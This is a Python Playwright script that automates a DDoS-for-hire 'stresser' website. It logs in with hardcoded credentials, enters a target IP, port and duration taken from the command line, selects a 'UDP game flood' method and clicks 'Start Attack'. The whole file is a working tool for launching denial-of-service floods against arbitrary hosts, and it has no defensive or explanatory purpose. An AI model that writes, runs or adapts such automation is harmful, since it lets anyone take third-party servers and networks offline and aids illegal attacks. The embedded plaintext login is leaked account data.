import sys
from playwright.sync_api import sync_playwright

# ========== CONFIGURATION (EDIT THESE) ==========
USERNAME = "Safe80"           # Your EtherStress login
PASSWORD = "React@1000"           # Your EtherStress password
PACKET_SIZE = "1400"                # Packet size (1-1400)
METHOD = "UDP game flood"           # Exact dropdown text
CONCURRENTS = "1"                   # Concurrent connections
THREADS = "1"                       # Number of threads

LOGIN_URL = "https://etherstress.su/login"
ATTACK_URL = "https://etherstress.su/attack"   # Correct attack panel URL

# ========== COMMAND LINE ARGUMENTS ==========
if len(sys.argv) < 4:
    print("Usage: python etherstress_auto.py <TARGET_IP> <TARGET_PORT> <DURATION>")
    print("Example: python etherstress_auto.py 1.2.3.4 443 60")
    sys.exit(1)

TARGET_IP = sys.argv[1]
TARGET_PORT = sys.argv[2]
DURATION = sys.argv[3]

# ========== PLAYWRIGHT AUTOMATION ==========
with sync_playwright() as p:
    # Launch Microsoft Edge (Playwright auto-locates it)
    browser = p.chromium.launch(
        channel="msedge",
        headless=False          # Set to True for invisible background execution
    )
    context = browser.new_context()
    page = context.new_page()

    print(f"[+] Target: {TARGET_IP}:{TARGET_PORT} for {DURATION} sec")
    print("[+] Logging in...")
    page.goto(LOGIN_URL)
    page.fill("#login-username", USERNAME)
    page.fill("#login-password", PASSWORD)
    page.click("#login-submit")

    # Wait for login to complete (attack page or dashboard)
    page.wait_for_url(lambda url: "etherstress.su" in url and "login" not in url, timeout=10000)
    print("[+] Login successful")

    print("[+] Navigating to attack panel...")
    page.goto(ATTACK_URL)
    page.wait_for_selector("text=Attack Hub", timeout=10000)

    print("[+] Filling attack parameters...")
    page.fill("input[placeholder='Target']", TARGET_IP)
    page.fill("input[placeholder='Port']", TARGET_PORT)
    page.fill("input[placeholder='Size']", PACKET_SIZE)
    page.fill("input[placeholder='Time']", DURATION)
    page.select_option("select", label=METHOD)

    # Optional fields – only fill if they exist
    if page.is_visible("input[placeholder='Concurrents']"):
        page.fill("input[placeholder='Concurrents']", CONCURRENTS)
    if page.is_visible("input[placeholder='Threads']"):
        page.fill("input[placeholder='Threads']", THREADS)

    print(f"[+] Launching attack on {TARGET_IP}:{TARGET_PORT}...")
    page.click("button:has-text('Start Attack')")

    print("[✓] Attack command sent!")
    input("Press Enter to close browser...")
    browser.close()